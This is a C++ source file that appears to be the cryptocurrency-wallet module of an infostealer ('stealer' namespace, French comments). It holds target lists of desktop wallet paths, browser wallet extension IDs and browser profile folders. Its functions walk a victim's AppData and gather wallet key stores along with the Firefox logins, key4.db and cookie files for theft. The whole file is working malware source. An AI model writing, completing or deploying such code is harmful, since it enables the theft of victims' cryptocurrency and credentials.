// stealer/crypto_wallet.cpp
#include "crypto_wallet.hpp"
#include "../util/xstr.hpp"
#include "../util/paths.hpp"   // util::appdata(), util::local_appdata()
#include <windows.h>
#include <filesystem>
#include <set>

namespace fs = std::filesystem;

namespace stealer {

// ── Wallets desktop ──────────────────────────────────────────────────────────
// Clé : APPDATA sauf mention contraire
static const std::vector<std::pair<std::string,std::string>> WALLETS = {
    {"Exodus",        "Exodus\\exodus.wallet"},
    {"Exodus_backup", "Exodus\\backups"},
    {"Electrum",      "Electrum\\wallets"},
    {"Atomic",        "atomic\\Local Storage\\leveldb"},
    {"Jaxx",          "com.liberty.jaxx\\IndexedDB"},
    {"Coinomi",       "Coinomi\\Coinomi\\wallets"},
    {"Guarda",        "Guarda\\Local Storage\\leveldb"},
    {"Wasabi",        "WalletWasabi\\Client\\Wallets"},
    {"Sparrow",       "Sparrow\\wallets"},
};

// ── Extensions navigateur ────────────────────────────────────────────────────
// ID vérifié Chrome Web Store (dec 2026)
static const std::vector<std::pair<std::string,std::string>> EXT_WALLETS = {
    {"nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask"},
    {"bfnaelmomeimhlpmgjnjophhpkkoljpa", "Phantom"},
    {"hnfanknocfeofbddgcijnmhnfnkdnaad", "Coinbase_Wallet"},   // corrigé
    {"ibnejdfjmmkpcnlpebklmnkoeoihofec", "BinanceChain"},
    {"fhbohimaelbohpjbbldcngcnapndodjp", "TrustWallet"},
    {"nphaiahljjhjoodaeihkbpbbefjeeobl", "Rabby"},
    {"egjidjbpglichdcondbcbdnbeeppgdph", "Exodus_ext"},
    {"mcohilncbfahbmgdjkbpemcciiolgcge", "OKX_Wallet"},
};

// Extensions de fichiers utiles — évite de grab du JS/PNG/locale
static const std::set<std::string> USEFUL_EXTS = {
    ".ldb", ".log", ".json", ".seco", ".wallet", ".key", ".dat", ".db"
};

// ── Navigateurs à scanner ────────────────────────────────────────────────────
// Relatifs à LOCAL_APPDATA
static const std::vector<std::string> BROWSER_UDIRS = {
    "Google\\Chrome\\User Data",
    "Microsoft\\Edge\\User Data",
    "BraveSoftware\\Brave-Browser\\User Data",
    "Opera Software\\Opera Stable",
    "Vivaldi\\User Data",
};

// ── Firefox ──────────────────────────────────────────────────────────────────
static void collect_firefox(std::vector<WalletFile>& out) {
    fs::path root = fs::path(util::appdata()) / "Mozilla\\Firefox\\Profiles";
    if (!fs::exists(root)) return;
    std::error_code ec;
    for (auto& p : fs::directory_iterator(root, ec)) {
        if (!p.is_directory()) continue;
        for (auto& fn : {
            std::string("logins.json"),
            std::string("key4.db"),
            std::string("cert9.db"),
            std::string("cookies.sqlite"),
        }) {
            fs::path f = p.path() / fn;
            if (fs::exists(f)) out.push_back({"Firefox", f.string()});
        }
    }
}

// ── Brave local wallet (fichiers natifs séparés des extensions) ──────────────
static void collect_brave_wallet(std::vector<WalletFile>& out) {
    fs::path base = fs::path(util::local_appdata())
                    / "BraveSoftware\\Brave-Browser\\User Data\\Default"
                    / "Local Extension Settings"
                    / "odbfpeeihdkbihmopkbjmoonfanlbfcl"; // Brave Wallet internal
    if (!fs::exists(base)) return;
    std::error_code ec;
    for (auto& f : fs::recursive_directory_iterator(base, ec))
        if (f.is_regular_file() && USEFUL_EXTS.count(f.path().extension().string()))
            out.push_back({"Brave_Wallet", f.path().string()});
}

// ── Main ─────────────────────────────────────────────────────────────────────
std::vector<WalletFile> steal_crypto_wallets() {
    std::vector<WalletFile> files;
    std::string ad  = util::appdata();
    std::string lad = util::local_appdata();

    // Desktop wallets
    for (auto& [name, rel] : WALLETS) {
        fs::path p = fs::path(ad) / rel;
        std::error_code ec;
        if (!fs::exists(p, ec)) continue;
        if (fs::is_directory(p, ec)) {
            for (auto& e : fs::recursive_directory_iterator(p, ec)) {
                if (!e.is_regular_file()) continue;
                std::string ext = e.path().extension().string();
                if (USEFUL_EXTS.count(ext))
                    files.push_back({name, e.path().string()});
            }
        } else {
            files.push_back({name, p.string()});
        }
    }

    // Extensions navigateur
    for (auto& [id, name] : EXT_WALLETS) {
        for (auto& brel : BROWSER_UDIRS) {
            fs::path bdir = fs::path(lad) / brel;
            std::error_code ec;
            if (!fs::exists(bdir, ec)) continue;
            for (auto& prof : fs::directory_iterator(bdir, ec)) {
                if (!prof.is_directory()) continue;
                std::string dn = prof.path().filename().string();
                // Seulement Default et Profile N — ignore les meta-dossiers
                if (dn != "Default" && dn.find("Profile") == std::string::npos) continue;

                fs::path ext_path = prof.path() / "Extensions" / id;
                if (!fs::exists(ext_path, ec)) {
                    // Certains navigateurs stockent dans Local Extension Settings
                    ext_path = prof.path() / "Local Extension Settings" / id;
                    if (!fs::exists(ext_path, ec)) continue;
                }
                for (auto& ver : fs::directory_iterator(ext_path, ec)) {
                    if (!ver.is_directory()) continue;
                    for (auto& f : fs::recursive_directory_iterator(ver.path(), ec)) {
                        if (!f.is_regular_file()) continue;
                        std::string fext = f.path().extension().string();
                        if (USEFUL_EXTS.count(fext))
                            files.push_back({name + "_ext", f.path().string()});
                    }
                }
            }
        }
    }

    collect_firefox(files);
    collect_brave_wallet(files);

    return files;
}

} // namespace stealer